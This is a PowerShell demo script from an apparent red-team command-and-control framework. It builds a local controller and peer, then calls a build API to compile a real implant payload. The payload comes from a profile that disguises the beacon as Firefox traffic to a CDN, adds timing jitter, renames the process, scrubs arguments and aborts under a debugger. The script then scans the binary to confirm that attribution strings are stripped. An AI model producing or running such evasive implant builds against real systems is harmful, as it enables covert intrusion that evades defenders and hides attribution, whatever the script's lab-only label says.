#!/usr/bin/env pwsh
# ──────────────────────────────────────────────────────────────────────────
#  Evasion Profile Builder — end-to-end pipeline demo (headless, PowerShell)
# ──────────────────────────────────────────────────────────────────────────
#  PowerShell twin of evasion-builder-demo.sh. Drives the controller's live
#  build pipeline WITHOUT a browser:
#
#    1. builds + starts a throwaway rascal (local IPC peer) and a loopback-only
#       controller web UI (`--graph`),
#    2. scrapes the random loopback URL the graph server prints,
#    3. shapes a malleable-C2 profile (Firefox/CDN identity + jitter + keying),
#    4. asks the build API to compile a REAL payload — by default with the
#       `docker` strategy, so the actual `go build` runs inside the isolated
#       `rd-kitgen-builder` container (`--network none`, repo mounted read-only),
#    5. streams the pipeline stages over SSE,
#    6. downloads the artifact and verifies it (real ELF + OPSEC strings scan).
#
#  Nothing is pushed anywhere; the auto-generated signing key never leaves the
#  loopback stream and is written into the work dir (never logged / argv).
#
#  Env knobs (same as the .sh):  STRATEGY, TARGET_OS, TARGET_ARCH, MODE,
#  GARBLE=1, KEEP=1, INTERACTIVE=1 (keep the UI up to experiment; Ctrl-C tears
#  down, add KEEP=1 to retain), DOCKER, MESH_PSK.
#
#  Run mode: with no INTERACTIVE env set and a TTY, the script ASKS whether to run
#  headless or interactive. Skip the prompt with -Run or the env var:
#      ./evasion-builder-demo.ps1 -Run headless      -Run interactive
#      $env:INTERACTIVE = '1'; ./evasion-builder-demo.ps1   (CI-safe: no prompt)
#  In interactive mode the run's generated signing key is printed for you.
#
#  Requires: pwsh 7+, go, docker (for STRATEGY=docker), and the `strings`
#  utility for the OPSEC scan (skipped with a warning if absent).
#
#  AUTHORIZED RED-TEAM / LAB USE ONLY.
# ──────────────────────────────────────────────────────────────────────────
#Requires -Version 7.0
param([string]$Run = '')   # 'headless' | 'interactive' — skips the startup prompt
$ErrorActionPreference = 'Stop'

# ── Locate the repo root (this script lives in demos/evasion-builder/) ──
$ScriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
$Root      = (Resolve-Path (Join-Path $ScriptDir '..' '..')).Path

# ── Config (env overrides) ──
function EnvOr($name, $default) { $v = [System.Environment]::GetEnvironmentVariable($name); if ($v) { $v } else { $default } }
$Docker     = if ($env:DOCKER) { $env:DOCKER } else { (Get-Command docker -ErrorAction SilentlyContinue).Source }
$Strategy   = EnvOr 'STRATEGY'    'docker'
$TargetOS   = EnvOr 'TARGET_OS'   'linux'
$TargetArch = EnvOr 'TARGET_ARCH' 'amd64'
$Mode       = EnvOr 'MODE'        'stageless'
$Garble     = (EnvOr 'GARBLE' '0') -eq '1'
$Keep       = (EnvOr 'KEEP'   '0') -eq '1'
# Run mode. INTERACTIVE=1 keeps the rascal + controller graph UI running after the
# automated run so you can experiment yourself; Ctrl-C then tears down (add KEEP=1 to
# retain). If INTERACTIVE is not set in the environment and no -Run arg was given AND
# stdin is a TTY, the script ASKS which mode (Choose-Mode below).
$InteractiveSet = $null -ne [System.Environment]::GetEnvironmentVariable('INTERACTIVE')
$Interactive    = (EnvOr 'INTERACTIVE' '0') -eq '1'
$Psk        = EnvOr 'MESH_PSK' 'evasion-builder-demo-psk'

# ── Output helpers ──
function Say ($m) { Write-Host "  $m" -ForegroundColor DarkGray }
function Ok  ($m) { Write-Host "  ✓ " -ForegroundColor Green -NoNewline; Write-Host $m }
function Warn($m) { Write-Host "  ! " -ForegroundColor Yellow -NoNewline; Write-Host $m }
function Hdr ($m) { Write-Host ""; Write-Host "▸ $m" -ForegroundColor Cyan }
function Die ($m) { Write-Host "  ✗ $m" -ForegroundColor Red; throw $m }

$WorkDir = Join-Path ([System.IO.Path]::GetTempPath()) ("evasion-demo." + [System.IO.Path]::GetRandomFileName().Substring(0,6))
New-Item -ItemType Directory -Force -Path $WorkDir | Out-Null
$Bin = Join-Path $WorkDir 'bin'; New-Item -ItemType Directory -Force -Path $Bin | Out-Null
$script:RascalProc = $null
$script:CtlProc    = $null
$Base = ''

function Cleanup {
    foreach ($p in @($script:CtlProc, $script:RascalProc)) {
        if ($p -and -not $p.HasExited) { try { $p.Kill($true) } catch {} }
    }
    if ($Keep) { Warn "KEEP=1 — leaving work dir $WorkDir (artifact + key inside)" }
    else { Remove-Item -Recurse -Force $WorkDir -ErrorAction SilentlyContinue }
}

# ── The malleable-C2 profile we build the payload against ──
function Profile-Json {
@'
{
  "name": "evasion-demo",
  "desc": "Firefox-fingerprinted beacon behind a CDN edge (demo)",
  "network": {
    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0",
    "tls_hello": "firefox",
    "headers": { "Accept-Language": "en-US,en;q=0.5", "DNT": "1" },
    "poll_url": "https://cdn.example.com/assets/v3/sync",
    "endpoints": ["/assets/v3/sync", "/assets/v3/telemetry", "/static/img/px.gif"],
    "tls_mimic_sni": "cdn.example.com",
    "poll_min_ms": 15000,
    "poll_max_ms": 90000,
    "jitter_sigma": 0.6,
    "jitter_burst": true,
    "work_hours_start": 8, "work_hours_end": 20,
    "sleep_start": 22, "sleep_end": 6
  },
  "disguise": { "process_name": "cdn-sync", "scrub_argv": true },
  "keying": { "min_cpus": 2, "abort_if_debugged": true }
}
'@
}

function Banner {
    Write-Host ""
    Write-Host "  ╔══════════════════════════════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "  ║   Evasion Profile Builder — live pipeline demo (headless)      ║" -ForegroundColor Cyan
    Write-Host "  ╚══════════════════════════════════════════════════════════════╝" -ForegroundColor Cyan
    $run = if ($Interactive) { 'interactive' } else { 'headless' }
    Say "strategy=$Strategy  target=$TargetOS/$TargetArch  mode=$Mode  garble=$Garble  run=$run"
    Say "work dir: $WorkDir"
}

# ── Decide headless vs interactive: honor an explicit arg/env, else ask on a TTY ──
function Choose-Mode {
    switch -Regex ($Run) {
        '^(headless|head|h)$'      { $script:Interactive = $false; return }
        '^(interactive|inter|i)$'  { $script:Interactive = $true;  return }
        '^$'                       { }   # no arg → fall through
        default { Die "unknown -Run mode '$Run' (use: headless | interactive)" }
    }
    if ($InteractiveSet) { return }               # explicit env → no prompt (CI-safe)
    if ([Console]::IsInputRedirected) { return }  # no TTY (piped / CI) → keep default
    Hdr 'How do you want to run?'
    Write-Host "  1) headless    — run the automated pipeline, verify the artifact, then exit + scrub (default)"
    Write-Host "  2) interactive — same run, then KEEP the graph UI up so you can experiment yourself"
    $ans = Read-Host '  choice [1]'
    if ($ans -match '^(2|i|interactive)$') { $script:Interactive = $true;  Say '→ interactive: the UI stays up after the run (Ctrl-C tears down)' }
    else                                   { $script:Interactive = $false; Say '→ headless: one-shot automated run' }
}

function Preflight {
    Hdr 'Preflight'
    foreach ($t in 'go','curl') { if (-not (Get-Command $t -ErrorAction SilentlyContinue)) { Die "missing dependency: $t" } }
    Ok 'go / curl present'
    if ($Strategy -eq 'docker') {
        if (-not $Docker) { Die 'docker not found (set $env:DOCKER) — or run with STRATEGY=host-kitgen' }
        & $Docker info *> $null; if ($LASTEXITCODE -ne 0) { Die 'docker daemon not reachable — start Docker or use STRATEGY=host-kitgen' }
        Ok "docker reachable"
        Say "the payload compile will run inside the rd-kitgen-builder container (--network none)"
    }
    if (-not (Test-Path (Join-Path $Root 'go.mod'))) { Die "repo root not found at $Root" }
}

function Build-Bins {
    Hdr 'Building controller + rascal (host)'
    Push-Location $Root
    try {
        & go build -o (Join-Path $Bin 'controller') ./controller/ ; if ($LASTEXITCODE -ne 0) { Die 'controller build failed' }
        & go build -o (Join-Path $Bin 'rascal')     ./rascal/     ; if ($LASTEXITCODE -ne 0) { Die 'rascal build failed' }
    } finally { Pop-Location }
    Ok 'controller + rascal built'
}

function Start-Rascal {
    Hdr 'Starting a throwaway rascal (local IPC peer)'
    $log = Join-Path $WorkDir 'rascal.log'
    $exe = Join-Path $Bin ('rascal' + $(if ($IsWindows) { '.exe' } else { '' }))
    $env:MESH_PSK = $Psk
    $script:RascalProc = Start-Process -FilePath $exe -ArgumentList @('--psk', $Psk, '--discovery', 'mdns') `
        -RedirectStandardOutput $log -RedirectStandardError (Join-Path $WorkDir 'rascal.err') `
        -PassThru -NoNewWindow
    for ($i = 0; $i -lt 20; $i++) {
        if ($script:RascalProc.HasExited) { Die "rascal exited early — see $log" }
        if ((Test-Path $log) -and (Select-String -Path $log -Pattern 'Node started' -Quiet)) { break }
        Start-Sleep -Milliseconds 500
    }
    Ok "rascal up (pid $($script:RascalProc.Id))"
}

function Start-Controller {
    Hdr 'Starting controller graph UI (loopback-only)'
    $log = Join-Path $WorkDir 'controller.log'
    $exe = Join-Path $Bin ('controller' + $(if ($IsWindows) { '.exe' } else { '' }))
    # Feed a blank line + hold stdin open so the REPL (and its web server) stays up.
    $psi = [System.Diagnostics.ProcessStartInfo]::new()
    $psi.FileName = $exe
    $psi.ArgumentList.Add('--graph')
    $psi.RedirectStandardInput  = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError  = $true
    $psi.UseShellExecute = $false
    $psi.EnvironmentVariables['MESH_PSK'] = $Psk
    $script:CtlProc = [System.Diagnostics.Process]::new()
    $script:CtlProc.StartInfo = $psi
    $sb = [System.Text.StringBuilder]::new()
    $onData = { if ($EventArgs.Data) { [void]$Event.MessageData.AppendLine($EventArgs.Data) } }
    Register-ObjectEvent -InputObject $script:CtlProc -EventName OutputDataReceived -Action $onData -MessageData $sb | Out-Null
    Register-ObjectEvent -InputObject $script:CtlProc -EventName ErrorDataReceived  -Action $onData -MessageData $sb | Out-Null
    [void]$script:CtlProc.Start()
    $script:CtlProc.BeginOutputReadLine(); $script:CtlProc.BeginErrorReadLine()
    $script:CtlProc.StandardInput.WriteLine('')
    for ($i = 0; $i -lt 40; $i++) {
        if ($script:CtlProc.HasExited) { $sb.ToString() | Set-Content $log; Die "controller exited — see $log" }
        $m = [regex]::Match($sb.ToString(), 'http://127\.0\.0\.1:\d+')
        if ($m.Success) { $script:Base = $m.Value; break }
        Start-Sleep -Milliseconds 500
    }
    $sb.ToString() | Set-Content $log
    if (-not $script:Base) { Die "graph URL not seen — see $log" }
    Ok "graph UI on $($script:Base)  (loopback-only, no auth by design)"
}

function Invoke-Api($method, $path, $bodyObj) {
    $uri = "$($script:Base)$path"
    if ($method -eq 'GET') { return Invoke-RestMethod -Method GET -Uri $uri }
    $json = if ($bodyObj -is [string]) { $bodyObj } else { $bodyObj | ConvertTo-Json -Depth 12 }
    return Invoke-RestMethod -Method POST -Uri $uri -ContentType 'application/json' -Body $json
}

function Show-Profiles {
    Hdr 'Built-in evasion presets'
    try { $r = Invoke-Api GET '/api/evasion/profiles' $null; Say ($r.names -join ', ') } catch { Warn 'profiles listing failed' }

    Hdr "Profile preview / honesty (rest-gaps for $TargetOS)"
    try {
        $body = "{`"goos`":`"$TargetOS`",`"profile`":$(Profile-Json)}"
        $r = Invoke-Api POST '/api/evasion/analyze' $body
        if ($r.restgaps -and $r.restgaps.Count -gt 0) { foreach ($g in $r.restgaps) { Write-Host "  ⚠ $g" -ForegroundColor Yellow } }
        else { Say '(no rest-gaps for this profile on this OS)' }
    } catch { Warn 'analyze failed' }
}

function Start-Build {
    Hdr "Starting build  ($Strategy strategy)"
    $req = @{
        goos     = $TargetOS
        goarch   = $TargetArch
        mode     = $Mode
        strategy = $Strategy
        garble   = $Garble
        profile  = (Profile-Json | ConvertFrom-Json)
    }
    $r = Invoke-Api POST '/api/evasion/build' $req
    $script:Job = $r.job
    if (-not $script:Job) { Die "build not started: $($r.error)" }
    Ok "job $($script:Job) accepted"
    if ($Strategy -eq 'docker') { Say 'first docker run also builds the rd-kitgen-builder image — this can take a minute' }
}

function Follow-Stream {
    Hdr 'Pipeline'
    $doneEv = $null; $errEv = $null
    # SSE over a raw HTTP stream; parse line-by-line.
    $req = [System.Net.HttpWebRequest]::Create("$($script:Base)/api/evasion/build/stream?job=$($script:Job)")
    $req.Timeout = 1200000; $req.ReadWriteTimeout = 1200000
    $resp = $req.GetResponse()
    $reader = [System.IO.StreamReader]::new($resp.GetResponseStream())
    try {
        while (($line = $reader.ReadLine()) -ne $null) {
            if (-not $line.StartsWith('data: ')) { continue }
            $ev = $line.Substring(6) | ConvertFrom-Json
            switch ($ev.type) {
                'stage' {
                    switch ($ev.state) {
                        'done'    { Write-Host "  ✓ $($ev.stage) " -ForegroundColor Green -NoNewline; Say $ev.detail }
                        'failed'  { Write-Host "  ✗ $($ev.stage) " -ForegroundColor Red   -NoNewline; Say $ev.detail }
                        'skipped' { Say "○ $($ev.stage) (skipped) $($ev.detail)" }
                        default   { Write-Host "  … $($ev.stage) " -ForegroundColor Yellow -NoNewline; Say $ev.detail }
                    }
                }
                'log'     { Say "   $($ev.line)" }
                'keypair' {
                    $ev.privKey | Set-Content -NoNewline -Path (Join-Path $WorkDir 'operator.key')
                    $ev.pubKey  | Set-Content -NoNewline -Path (Join-Path $WorkDir 'operator.pub')
                    Write-Host "  🔑 auto-generated signing keypair (loopback only)" -ForegroundColor Yellow
                    Say "   pub:  $($ev.pubKey)"
                    if ($Interactive) {
                        Write-Host "     priv: $($ev.privKey)"
                        Say "   (also saved → $WorkDir/operator.key; this signs the payload — the loopback UI"
                        Say "    itself needs no login. Use 'sign <priv>' if a controller wants auth)"
                    } else {
                        Say "   priv: saved → $WorkDir/operator.key (never logged; re-run interactive to show it)"
                    }
                }
                'done'  { $doneEv = $ev; break }
                'error' { $errEv  = $ev; break }
            }
            if ($doneEv -or $errEv) { break }
        }
    } finally { $reader.Dispose(); $resp.Close() }
    if ($errEv) { Die "build failed: $($errEv.detail)" }
    if (-not $doneEv) { Die "stream ended without a 'done' event — see $WorkDir/controller.log" }
    $script:Done = $doneEv
}

function Verify-Artifact {
    Hdr 'Artifact'
    $name = if ($script:Done.artifact) { $script:Done.artifact } else { 'payload' }
    $out  = Join-Path $WorkDir $name
    Invoke-WebRequest -Uri "$($script:Base)/api/evasion/build/artifact?job=$($script:Job)" -OutFile $out
    if (-not (Test-Path $out) -or (Get-Item $out).Length -eq 0) { Die 'artifact is empty' }
    $sz = (Get-Item $out).Length
    Ok "downloaded $name  ($sz bytes, engine sha256=$($script:Done.sha256.Substring(0,16))…)"
    if (Get-Command file -ErrorAction SilentlyContinue) { Say "type: $(& file -b $out)" }

    Hdr 'OPSEC string check'
    if (-not (Get-Command strings -ErrorAction SilentlyContinue)) { Warn "'strings' not available — skipped OPSEC scan"; return }
    $all   = & strings $out
    $names = $all | Select-String -Pattern 'raccoons-den|raccoon|benjitrapp' -CaseSensitive:$false
    $paths = ($all | Select-String -Pattern 'internal/sync-mesh').Count
    if ($names) {
        Warn 'attribution/name strings leaked into the artifact:'
        $names | Select-Object -First 8 | ForEach-Object { Say "   $_" }
        Die 'OPSEC check FAILED (this is the enforced CI tripwire)'
    }
    Ok 'no framework/attribution strings in the binary (the enforced CI tripwire is clean)'
    if ($Garble) {
        if ($paths -gt 0) { Warn "$paths 'internal/sync-mesh' paths survived a GARBLE=1 build — expected 0"; Die 'OPSEC check FAILED (garble did not strip package paths)' }
        Ok 'garble stripped all internal package paths (production-grade)'
    } else {
        Say "note: $paths 'internal/sync-mesh' import paths are present — expected for a non-garbled"
        Say "      build; the production GARBLE=1 (garble -literals -tiny) build strips them."
        Say "      re-run with GARBLE=1 to verify a hardened payload."
    }
}

function Summary {
    Hdr 'Done'
    Ok 'the evasion pipeline produced a verified, OPSEC-clean payload'
    Say "profile → build ($Strategy) → stream → artifact → verify all green"
    if ($Keep) { Say "artifact + key kept under $WorkDir" }
    elseif (-not $Interactive) {
        Say 'work dir scrubbed (leave-no-trace); re-run with KEEP=1 to inspect the artifact'
        Say 'set $env:INTERACTIVE = "1" to keep the UI up and experiment yourself'
    }
}

function Interactive-Hold {
    Hdr 'Interactive — experiment yourself'
    Ok 'the throwaway rascal + controller graph UI are still running'
    Write-Host "  Graph UI   $($script:Base)" -ForegroundColor Cyan
    Say 'open the Evasion builder → tweak the profile → hit Execute to build again live'
    Say 'the local throwaway rascal shows up as a peer you can task (loopback-only, no auth by design)'
    # Login / signing key. The graph UI here is loopback-only (no auth), so no login
    # is required — but since interactive was explicitly chosen, surface the run's
    # generated signing key so it's in hand (it signs the built payload).
    $keyFile = Join-Path $WorkDir 'operator.key'
    $pubFile = Join-Path $WorkDir 'operator.pub'
    if ((Test-Path $keyFile) -and (Get-Item $keyFile).Length -gt 0) {
        Write-Host ''
        Write-Host "  🔑 signing key for this run" -ForegroundColor Cyan -NoNewline; Write-Host " (the UI itself needs no login — loopback)" -ForegroundColor DarkGray
        if ((Test-Path $pubFile) -and (Get-Item $pubFile).Length -gt 0) { Say "   public : $((Get-Content $pubFile -Raw).Trim())" }
        Say "   private: $((Get-Content $keyFile -Raw).Trim())"
        Say "   (paste into 'sign <priv>' in a controller REPL / the UI sign-in if one demands auth)"
    }
    Write-Host ''
    Say "artifact + generated key are under $WorkDir"
    Write-Host ''
    if ($Keep) { Say 'press Ctrl-C to stop the procs; KEEP=1 → the work dir is retained for inspection' }
    else       { Say 'press Ctrl-C to tear everything down (leave-no-trace: work dir + procs scrubbed)' }
    # Block until the controller exits or the operator interrupts (finally → Cleanup).
    while ($script:CtlProc -and -not $script:CtlProc.HasExited) { Start-Sleep -Seconds 2 }
    Warn "controller exited — see $WorkDir/controller.log"
}

try {
    Choose-Mode
    Banner
    Preflight
    Build-Bins
    Start-Rascal
    Start-Controller
    Show-Profiles
    Start-Build
    Follow-Stream
    Verify-Artifact
    Summary
    if ($Interactive) { Interactive-Hold }
} finally {
    Cleanup
    Get-EventSubscriber -ErrorAction SilentlyContinue | Unregister-Event -ErrorAction SilentlyContinue
}
